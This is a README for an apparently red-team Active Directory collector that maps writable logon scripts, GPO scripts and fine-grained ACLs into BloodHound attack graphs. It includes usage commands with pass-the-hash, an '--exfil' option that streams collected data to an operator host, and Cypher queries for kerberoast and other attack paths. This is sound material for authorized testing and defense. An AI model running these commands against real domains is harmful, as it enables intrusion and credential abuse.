# logondigest

BloodHound CE doesn't see two things that decide a lot of real intrusions: the
paths a user executes at logon, and the fine-grained object ACLs whose property
GUIDs the default collector never maps.

`logondigest` collects both over LDAP and SMB in a single run and emits an
[OpenGraph](https://bloodhound.specterops.io/opengraph/overview) payload you
upload to BloodHound.

```
Principal -[LogonPath_Write]-> LogonPath_Target -[LogonPath_UsedBy]-> User
Principal -[LogonPath_WriteAttr]-> AD object        (attribute named in the edge)
Principal -[LogonPath_ExtendedRight]-> AD object    (right named in the edge)
Principal -[LogonPath_WriteObject]-> AD object      (generic write ACE)
```

## What it collects

**Logon-executed paths** — attributes that run or are read when a user logs on:

| Attribute | Resolved to |
|---|---|
| `scriptPath` | `\\<domain>\NETLOGON\<name>` when relative, used as-is when UNC |
| `homeDirectory` | UNC, or flagged `local_only` |
| `profilePath` | UNC, or flagged `local_only` |
| `msTSHomeDirectory` | UNC, or flagged `local_only` |
| `msTSProfilePath` | UNC, or flagged `local_only` |

**Scripts pushed by GPO** — every policy object (`gPCFileSysPath`) is walked for
`User\Scripts\Logon` and `Machine\Scripts\Startup`, both `scripts.ini` and
`psscripts.ini`. Each declared script becomes a `LogonPath_Target` node with a
`LogonPath_UsedBy` edge to the GPO's `objectid`, so a writable script that runs
on every machine of the domain shows up as a path.

For each target it reads the DACL over SMB and keeps write-bearing ACEs
(`GenericAll`, `GenericWrite`, `WriteData`, `AppendData`, `WriteDAC`,
`WriteOwner`).

**Object ACLs** — reads `nTSecurityDescriptor` on users, computers and groups
and resolves ACE GUIDs through the schema:

- `schemaIDGUID` → attribute name (`CN=Schema,CN=Configuration,...`)
- `rightsGuid` → extended right name (`CN=Extended-Rights,CN=Configuration,...`)

so an ACE granting write on `servicePrincipalName`, `msDS-KeyCredentialLink`,
`msDS-AllowedToActOnBehalfOfOtherIdentity`, `altSecurityIdentities` and friends
becomes an edge with the attribute and the known attack in its properties.

## Requirements

- BloodHound CE **v8.0.0+** on PostgreSQL for a structured graph and full
  pathfinding (BloodHound Enterprise also works). On Neo4j many OpenGraph
  features work with functional and performance limits.
- Python 3.8+, `pip install ldap3 impacket`
- A domain account able to read `nTSecurityDescriptor` on the target objects
  (a standard authenticated user reads most of them) and `READ_CONTROL` on the
  script/home targets.

## Usage

One command, from a DC IP and credentials — the domain, naming contexts, schema
and extended rights are discovered after the bind:

```bash
./logondigest.py --dc 10.10.10.10 -u user -p 'Passw0rd!' --out payload.json
```

```bash
# logon paths only / object ACLs only
./logondigest.py --dc 10.10.10.10 -u user -p 'pass' --mode paths
./logondigest.py --dc 10.10.10.10 -u user -p 'pass' --mode objects

# LDAP only, no SMB (dry run)
./logondigest.py --dc 10.10.10.10 -u user -p 'pass' --no-acl

# pass-the-hash for the SMB side
./logondigest.py --dc 10.10.10.10 -u user -H aad3b435b51404ee:...:nthash

# also dump the raw LDAP result as LDIF
./logondigest.py --dc 10.10.10.10 -u user -p 'pass' --ldif dump.ldif

# LDAPS (falls back to 389 with a warning if 636 is broken)
./logondigest.py --dc dc01.corp.local -u user -p 'pass' --ldaps

# several domain controllers in one payload
./logondigest.py --dc "dc01.corp.local, dc02.corp.local" -u user -p 'pass'

# skip GPO parsing, and how many parallel SMB readers
./logondigest.py --dc 10.10.10.10 -u user -p 'pass' --no-gpo --threads 16
```

## Streaming results to your machine

Useful when the collector runs from a host with no usable filesystem or no way
to get the file back. The operator listens, the target streams logs and
artifacts as newline-delimited JSON:

```bash
# operator
./logondigest.py --listen 4444

# target
./logondigest.py --dc 10.10.10.10 -u user -p 'pass' --exfil 10.10.14.2:4444
```

The listener prints the log lines as they arrive and writes every received
`payload` / `ldif` message to a local file. If the stream cannot be
established the run continues locally and says so; it never blocks collection.

Output summary:

```
[+] schema : 1543 attributs, 42 droits etendus
[+] 812 objets
[+] 0 noeuds, 396 aretes -> payload.json
    LogonPath_WriteAttr          211
    LogonPath_WriteObject        105
    LogonPath_ExtendedRight       63
    LogonPath_UsedBy              17
[+] ecritures d'attribut a impact : 38
    serviceprincipalname -> S-1-5-21-...-1105 (targeted_kerberoast)
```

## One command, no manual steps

With API access to BloodHound the whole chain runs in a single command: the
extension is installed, then the payload is uploaded to an ingest job and the
job status is polled until it completes.

```bash
./logondigest.py --dc 10.10.10.10 -u user -p 'pass' \
    --bloodhound https://bh.local --bh-user admin --bh-pass 'adminpass'
```

Output of that run:

```
[+] extension LogonPath installee (HTTP 201)
[*] job d'upload 7
[+] fichier envoye, job 7 cloture
    job 7 : Complete
[+] ingestion terminee
```

Sequence used: `PUT /api/v2/extensions` → `POST /api/v2/file-upload/start` →
`POST /api/v2/file-upload/{id}` → `POST /api/v2/file-upload/{id}/end` →
`GET /api/v2/file-upload`. Pass `--bh-token` instead of user/pass to reuse an
existing JWT.

Without API access, `--zip` writes two drag-and-drop archives:

```bash
./logondigest.py --dc 10.10.10.10 -u user -p 'pass' --zip
# payload.zip            -> File Ingest
# payload-extension.zip  -> OpenGraph Management (contains schema.json)
```

Install the extension first, then the data. Without the schema the payload
still ingests as a generic graph: searchable, but not path-findable.

## Querying

Shortest path that goes through a writable logon script:

```cypher
MATCH p=shortestPath((s:User {owned:true})-[*1..]->(u:User))
WHERE ANY(r IN relationships(p) WHERE type(r) STARTS WITH "LogonPath_")
RETURN p
```

Targeted kerberoast via a property write:

```cypher
MATCH p=(a)-[r:LogonPath_WriteAttr]->(b)
WHERE r.attribute = "serviceprincipalname"
RETURN p
```

Everything an attacker can reach by writing an attribute with a known impact:

```cypher
MATCH p=(a)-[r:LogonPath_WriteAttr]->(b)
WHERE r.attack <> ""
RETURN p
```

## Known limits

- Local paths (`C:\...`) have no remotely readable ACL: flagged `local_only`,
  no write edge emitted.
- One forest per run: several `--dc` values are collected into one payload, but
  cross-domain SIDs resolved by name only work inside the domains you passed.
- File ACLs need either a working SMB2 `QUERY_INFO` or `smbcacls` on the host
  running the collector. Some servers return an empty security descriptor to
  impacket (seen on Server 2019) — the fallback covers it only when `smbcacls`
  is installed, otherwise the node carries `acl_error`.
- Inherited ACEs are kept as edges: a grant inherited from a parent share is
  real, it just isn't a direct grant.
- The edges attach to existing AD nodes by `objectid` (the SID). If SharpHound
  has not collected the domain, those endpoints do not resolve and the edges
  are dropped.
- Tested offline against synthetic security descriptors. The LDAP bind, the
  SMB descriptor read and the schema resolution need a live domain.

## Roadmap

- [x] extension `schema.json`
- [x] GPO script collection (`gPCFileSysPath` → `Scripts.ini` → SYSVOL ACL)
- [x] ingest via API (`PUT /api/v2/extensions`, then `file-upload/start|{id}|{id}/end`)
- [ ] ACE inheritance chain in edge properties

## Legal

For authorized security testing only. You need explicit permission to query a
domain and read its ACLs.

BloodHound is a trademark of SpecterOps. This project is not affiliated with,
sponsored by, or endorsed by SpecterOps.

## License

MIT — see [LICENSE](LICENSE).
